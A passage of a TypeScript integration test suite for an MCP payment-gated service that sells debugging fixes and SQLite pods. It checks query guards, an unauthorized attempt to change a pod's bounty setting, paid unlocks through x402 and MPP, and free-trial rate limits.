    const qRes = await callMcpTool("query_pod", {
      id: podId,
      cap: readCap,
      sql: "SELECT code, replace(msg, 'timeout', 'recovered') AS clean_msg FROM logs WHERE rowid IN (SELECT rowid FROM logs_fts WHERE logs_fts MATCH 'timeout')",
      fmt: "json",
    });
    expect(qRes.isError).toBe(false);
    expect(qRes.json.rows).toEqual([[502, "upstream gateway recovered"]]);

    // Cross-join scan guard works on real workerd DO SQLite too!
    const crossRes = await callMcpTool("query_pod", {
      id: podId,
      cap: readCap,
      sql: "SELECT COUNT(*) FROM logs a, logs b, logs c",
      fmt: "json",
    });
    expect(crossRes.isError).toBe(true);
    expect(crossRes.json.err).toContain("ERR_CROSS_JOIN_SCAN_BLOCKED");

    // Audit #5: Attacker paying $0.01 without cap MUST NOT be able to make owner's pod public (and MUST NOT even settle!)
    const settleBeforeAttack = settleCalls;
    const attackRefuelTok = await buildX402Token(
      "refuel_pod",
      { id: podId, public_bounty: true, fmt: "json" },
      attacker.address,
      nextNonce()
    );
    const attackRefuel = await callMcpTool(
      "refuel_pod",
      { id: podId, public_bounty: true, fmt: "json" },
      attackRefuelTok
    );
    expect(attackRefuel.isError).toBe(true);
    expect(attackRefuel.json.err).toBe("ERR_POD_FORBIDDEN_BOUNTY_CHANGE");
    expect(settleCalls).toBe(settleBeforeAttack);

    // Capless peek_pod still fails while private
    const caplessDenied = await callMcpTool("peek_pod", { id: podId, fmt: "json" });
    expect(caplessDenied.isError).toBe(true);

    // Owner wallet CAN flip public_bounty = true via refuel_pod
    const ownerRefuelTok = await buildX402Token(
      "refuel_pod",
      { id: podId, public_bounty: true, fmt: "json" },
      owner.address,
      nextNonce()
    );
    const ownerRefuel = await callMcpTool(
      "refuel_pod",
      { id: podId, public_bounty: true, fmt: "json" },
      ownerRefuelTok
    );
    expect(ownerRefuel.isError).toBe(false);
    expect(ownerRefuel.json.pod.publicBounty).toBe(true);

    const caplessAllowed = await callMcpTool("peek_pod", { id: podId, fmt: "json" });
    expect(caplessAllowed.isError).toBe(false);
    expect(caplessAllowed.json.pod.public_bounty).toBe(true);
  });

  it("supports stock-MCP `payment` arg via standalone sign-lore.mjs AND high-recall scout_lore matching", async () => {
    const author = privateKeyToAccount(generatePrivateKey());
    const buyerPk = generatePrivateKey();
    const buyer = privateKeyToAccount(buyerPk);

    // Seed an entry under `@ai-sdk/mcp` with st=null and an entry under `stripe`
    const mcpInscribeArgs = {
      pkg: "@ai-sdk/mcp",
      ver: ">=1.0.0",
      err: "AI_NoSuchToolError",
      st: null,
      cause: "SEMVER_REG",
      fix: { k: "patch" as const, diff: SAMPLE_U1_DIFF, glob: "src/client.ts" },
      fmt: "json" as const,
    };
    const mcpInsTok = await buildX402Token("inscribe_lore", mcpInscribeArgs, author.address, nextNonce());
    const mcpIns = await callMcpTool("inscribe_lore", mcpInscribeArgs, mcpInsTok);
    expect(mcpIns.isError).toBe(false);
    const mcpLoreId: string = mcpIns.json.id;

    const stripeInscribeArgs = {
      pkg: "stripe",
      ver: "17.x",
      err: "err_stale_api_version",
      st: 400,
      cause: "UNDOC_PARAM",
      fix: { k: "patch" as const, diff: SAMPLE_U1_DIFF, glob: "src/client.ts" },
      fmt: "json" as const,
    };
    const stripeInsTok = await buildX402Token(
      "inscribe_lore",
      stripeInscribeArgs,
      author.address,
      nextNonce()
    );
    expect((await callMcpTool("inscribe_lore", stripeInscribeArgs, stripeInsTok)).isError).toBe(false);

    // 1. High-recall scout_lore: sibling package (`ai` -> `@ai-sdk/mcp`) + null status tolerance (`st: 400`)
    const siblingScout = await callMcpTool("scout_lore", {
      pkg: "ai",
      err: "AI_NoSuchToolError",
      st: 400,
      fmt: "json",
    });
    expect(siblingScout.isError).toBe(false);
    expect(siblingScout.json.hits.some((h: any) => h.id === mcpLoreId)).toBe(true);

    // 2. High-recall scout_lore: API hostname (`api.stripe.com` -> `stripe`) + reverse error containment
    const hostScout = await callMcpTool("scout_lore", {
      pkg: "api.stripe.com",
      err: "Runtime error: err_stale_api_version occurred in request",
      fmt: "json",
    });
    expect(hostScout.isError).toBe(false);
    expect(hostScout.json.hits.some((h: any) => h.err === "err_stale_api_version")).toBe(true);

    // 3. Stock-MCP `payment` arg flow without `_meta['x402/payment']` or HTTP headers
    const unpaidChallenge = await callMcpTool("unlock_lore", { id: mcpLoreId, fmt: "toon" });
    expect(unpaidChallenge.isError).toBe(true);
    expect(unpaidChallenge.json.error).toBe("PAYMENT_REQUIRED");

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "milky-stock-mcp-"));
    const tmpScript = path.join(tmpDir, "sign-lore.mjs");
    fs.writeFileSync(tmpScript, SIGN_LORE_MJS, "utf8");
    try {
      const signEnv = { ...process.env, X402_PRIVATE_KEY: buyerPk, SOLANA_PRIVATE_KEY: "" };
      const payOut = JSON.parse(
        execFileSync(process.execPath, [tmpScript, "pay", unpaidChallenge.text], {
          env: signEnv,
          encoding: "utf8",
        })
      );

      // Call unlock_lore with ONLY the `payment` tool argument (no _meta!)
      const paidUnlock = await callMcpTool("unlock_lore", {
        id: mcpLoreId,
        payment: payOut.payment,
        fmt: "toon",
      });
      expect(paidUnlock.isError).toBe(false);
      expect(paidUnlock.text).toContain("patch:\n@src/client.ts");
      const stubMatch = paidUnlock.text.match(/^stub\{[^}]+\}:\n\s{2}([^,]+),/m);
      expect(stubMatch).not.toBeNull();
      const stubId = stubMatch![1];

      // Appraise via standalone sign-lore.mjs -> +1000 uUSDC store credit
      const appraiseOut = JSON.parse(
        execFileSync(process.execPath, [tmpScript, "appraise", stubId, "true", "none"], {
          env: signEnv,
          encoding: "utf8",
        })
      );
      const appraiseRes = await callMcpTool("appraise_lore", {
        stub: stubId,
        worked: true,
        flag: "none",
        sig: appraiseOut.sig,
        fmt: "json",
      });
      expect(appraiseRes.isError).toBe(false);
      expect(appraiseRes.json.add_u).toBe(1000);
      expect(appraiseRes.json.tab.cred_u).toBeGreaterThanOrEqual(1000);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it("v1.2.0: exposes standalone Tempo MPP tools, dual-rail HTTP 402 Bazaar REST endpoints, and 2/day house-only try_lore", async () => {
    // 1. Live tools/list includes Tempo MPP tools WITHOUT Stripe keys + try_lore
    const listRes = await worker.fetch("http://milkycache.dev/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json", Accept: "application/json, text/event-stream" },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list", params: {} }),
    });
    expect(listRes.status).toBe(200);
    const listedTools = (((await listRes.json()) as any).result?.tools ?? []).map((t: any) => t.name);
    expect(listedTools).toContain("try_lore");
    expect(listedTools).toContain("unlock_lore_session");
    expect(listedTools).toContain("query_pod_session");
    expect(listedTools).toContain("topup_credits_mpp");

    // 2. Seed one house-seeded entry (author = TEST_VAULT, stake_locked_uusdc = 0) and one external entry
    const houseAuthor = TEST_VAULT;
    const extAuthor = privateKeyToAccount(generatePrivateKey()).address;
    const buyer = privateKeyToAccount(generatePrivateKey()).address;

    const houseInscribeArgs = {
      pkg: "hono",
      ver: ">=4.0.0",
      st: 400,
      err: "ERR_HOUSE_TRIAL_TEST",
      cause: "UNDOC_PARAM",
      payout_wallet: houseAuthor,
      fix: { k: "patch", diff: SAMPLE_U1_DIFF },
      fmt: "json",
    };
    const houseInsTok = await buildX402Token("inscribe_lore", houseInscribeArgs, houseAuthor, nextNonce());
    const houseIns = await callMcpTool("inscribe_lore", houseInscribeArgs, houseInsTok);
    expect(houseIns.isError).toBe(false);
    const houseLoreId = houseIns.json.id as string;

    // Reset house row stake_locked_uusdc = 0 to match harvester house-seeded rows
    const wranglerCli = path.resolve("node_modules/wrangler/bin/wrangler.js");
    execFileSync(
      process.execPath,
      [
        wranglerCli,
        "d1",
        "execute",
        "milky-storage-db",
        "--local",
        "--persist-to",
        tmpDir,
        "--command",
        `UPDATE lore_entries SET stake_locked_uusdc = 0, crown_tier = 1 WHERE lore_id = '${houseLoreId}'`,
      ],
      { stdio: "ignore" }
    );

    const extInscribeArgs = {
      pkg: "hono",
      ver: ">=4.0.0",
      st: 400,
      err: "ERR_EXTERNAL_PAID_ONLY",
      cause: "UNDOC_PARAM",
      fix: { k: "patch", diff: SAMPLE_U1_DIFF },
      fmt: "json",
    };
    const extInsTok = await buildX402Token("inscribe_lore", extInscribeArgs, extAuthor, nextNonce());
    const extIns = await callMcpTool("inscribe_lore", extInscribeArgs, extInsTok);
    expect(extIns.isError).toBe(false);
    const extLoreId = extIns.json.id as string;

    // 3. Free GET /v1/lore/scout returns file + delta preview metadata
    const scoutHttp = await worker.fetch(
      "http://milkycache.dev/v1/lore/scout?pkg=hono&err=ERR_HOUSE_TRIAL_TEST&fmt=json"
    );
    expect(scoutHttp.status).toBe(200);
    const scoutJson = (await scoutHttp.json()) as any;
    expect(scoutJson.hits[0].id).toBe(houseLoreId);
    expect(scoutJson.hits[0].file).toBe("src/client.ts");
    expect(scoutJson.hits[0].delta).toBe("+1/-1");
    expect(scoutJson.free_trial_daily).toBe(2);

    // 4. Free taste test POST /v1/lore/try: blocks external entry (403), allows 2 house unlocks, blocks 3rd (429)
    const extTry = await worker.fetch("http://milkycache.dev/v1/lore/try", {
      method: "POST",
      headers: { "Content-Type": "application/json", "CF-Connecting-IP": "198.51.100.77" },
      body: JSON.stringify({ id: extLoreId, fmt: "json" }),
    });
    expect(extTry.status).toBe(403);
    expect(((await extTry.json()) as any).err).toBe("ERR_TRIAL_HOUSE_ONLY");

    const try1 = await worker.fetch("http://milkycache.dev/v1/lore/try", {
      method: "POST",
      headers: { "Content-Type": "application/json", "CF-Connecting-IP": "198.51.100.77" },
      body: JSON.stringify({ id: houseLoreId, fmt: "json" }),
    });
    expect(try1.status).toBe(200);
    const try1Json = (await try1.json()) as any;
    expect(try1Json.trial).toBe(1);
    expect(try1Json.trial_left).toBe(1);
    expect(try1Json.stub).toBeUndefined();
    expect(try1Json.remediation.diff).toContain("apiVersion");

    const try2 = await worker.fetch("http://milkycache.dev/v1/lore/try", {
      method: "POST",
      headers: { "Content-Type": "application/json", "CF-Connecting-IP": "198.51.100.77" },
      body: JSON.stringify({ id: houseLoreId, fmt: "json" }),
    });
    expect(try2.status).toBe(200);
    expect(((await try2.json()) as any).trial_left).toBe(0);

    const try3 = await worker.fetch("http://milkycache.dev/v1/lore/try", {
      method: "POST",
      headers: { "Content-Type": "application/json", "CF-Connecting-IP": "198.51.100.77" },
      body: JSON.stringify({ id: houseLoreId, fmt: "json" }),
    });
    expect(try3.status).toBe(429);
    expect(((await try3.json()) as any).err).toBe("ERR_TRIAL_LIMIT_REACHED");

    // 5. Dual-rail HTTP 402 challenge on POST /v1/lore/unlock & POST /v1/pod/open includes Bazaar extension + MPP WWW-Authenticate
    const unpaidRest = await worker.fetch("http://milkycache.dev/v1/lore/unlock", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ id: houseLoreId, fmt: "json" }),
    });
    expect(unpaidRest.status).toBe(402);
    const payReqHdr = unpaidRest.headers.get("PAYMENT-REQUIRED");
    const wwwAuthHdr = unpaidRest.headers.get("WWW-Authenticate");
    expect(payReqHdr).toBeTruthy();
    expect(wwwAuthHdr).toContain("Payment");
    const unpaidBody = (await unpaidRest.json()) as any;
    expect(unpaidBody.extensions?.bazaar?.info?.input?.method).toBe("POST");
    expect(unpaidBody.extensions?.bazaar?.info?.input?.bodyType).toBe("json");
    expect(unpaidBody.resource?.url).toBe("http://milkycache.dev/v1/lore/unlock");

    // Paid HTTP x402 unlock settles and returns PAYMENT-RESPONSE receipt header
    const req0 = unpaidBody.accepts[0];
    const restPayToken = btoa(
      JSON.stringify({
        x402Version: 2,
        resource: unpaidBody.resource,
        extensions: unpaidBody.extensions,
        accepted: req0,
        payload: {
          signature: "0x" + "22".repeat(65),
          authorization: {
            from: buyer,
            to: req0.payTo,
            value: req0.amount,
            validAfter: "0",
            validBefore: String(Math.floor(Date.now() / 1000) + 300),
            nonce: nextNonce(),
          },
        },
      })
    );
    const paidRest = await worker.fetch("http://milkycache.dev/v1/lore/unlock", {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "PAYMENT-SIGNATURE": restPayToken,
      },
      body: JSON.stringify({ id: houseLoreId, fmt: "json" }),
    });
    expect(paidRest.status).toBe(200);
    expect(paidRest.headers.get("PAYMENT-RESPONSE")).toBeTruthy();
    const paidRestJson = (await paidRest.json()) as any;
    expect(paidRestJson.id).toBe(houseLoreId);
    expect(paidRestJson.stub?.id).toBeTruthy();

    // POST /v1/pod/open unpaid 402 check
    const unpaidPod = await worker.fetch("http://milkycache.dev/v1/pod/open", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ table: "events", fmt: "json" }),
    });
    expect(unpaidPod.status).toBe(402);
    expect(unpaidPod.headers.get("PAYMENT-REQUIRED")).toBeTruthy();
    expect(unpaidPod.headers.get("WWW-Authenticate")).toContain("Payment");
    const unpaidPodJson = (await unpaidPod.json()) as any;
    expect(unpaidPodJson.extensions?.bazaar?.info?.input?.method).toBe("POST");

    // Solvency invariant still holds after trials + paid REST unlocks
    const statsRes = await worker.fetch("http://milkycache.dev/stats");
    expect(statsRes.status).toBe(200);
    expect(((await statsRes.json()) as any).solvency_invariant_ok).toBe(true);
  }, 30_000);
});
